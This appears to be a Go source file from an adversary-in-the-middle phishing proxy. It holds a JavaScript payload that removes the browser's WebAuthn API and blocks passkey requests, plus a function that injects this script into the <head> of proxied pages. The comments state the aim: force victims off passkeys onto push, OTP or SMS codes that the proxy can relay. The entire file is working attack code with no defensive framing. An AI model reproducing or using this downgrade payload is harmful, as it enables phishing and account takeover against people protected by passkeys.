package core

import "strings"

// passkeySuppressJS removes the WebAuthn API surface so the target's
// feature detection sees a browser without passkey support and falls back
// to the next auth method (push / OTP / SMS) — which the proxy can relay.
const passkeySuppressJS = `(function(){
try{
  Object.defineProperty(window,'PublicKeyCredential',{value:undefined,configurable:false});
}catch(e){}
try{
  if(navigator.credentials){
    var og=navigator.credentials.get.bind(navigator.credentials);
    var oc=navigator.credentials.create.bind(navigator.credentials);
    navigator.credentials.get=function(o){
      if(o&&o.publicKey){return Promise.reject(new DOMException('NotSupportedError','NotSupportedError'));}
      return og(o);
    };
    navigator.credentials.create=function(o){
      if(o&&o.publicKey){return Promise.reject(new DOMException('NotSupportedError','NotSupportedError'));}
      return oc(o);
    };
  }
}catch(e){}
try{
  if(window.PublicKeyCredential) delete window.PublicKeyCredential;
}catch(e){}
})();`

// injectPasskeySuppress prepends the suppression script to the body.
// Runs before any site JS so feature detection sees the patched API.
func injectPasskeySuppress(body []byte) []byte {
	s := string(body)
	if strings.Contains(s, "PublicKeyCredential") && strings.Contains(s, "NotSupportedError") {
		return body // already injected
	}
	script := "<script>" + passkeySuppressJS + "</script>"
	low := strings.ToLower(s)
	if i := strings.Index(low, "<head"); i >= 0 {
		if j := strings.Index(s[i:], ">"); j >= 0 {
			at := i + j + 1
			return []byte(s[:at] + script + s[at:])
		}
	}
	// no <head> — prepend
	return []byte(script + s)
}
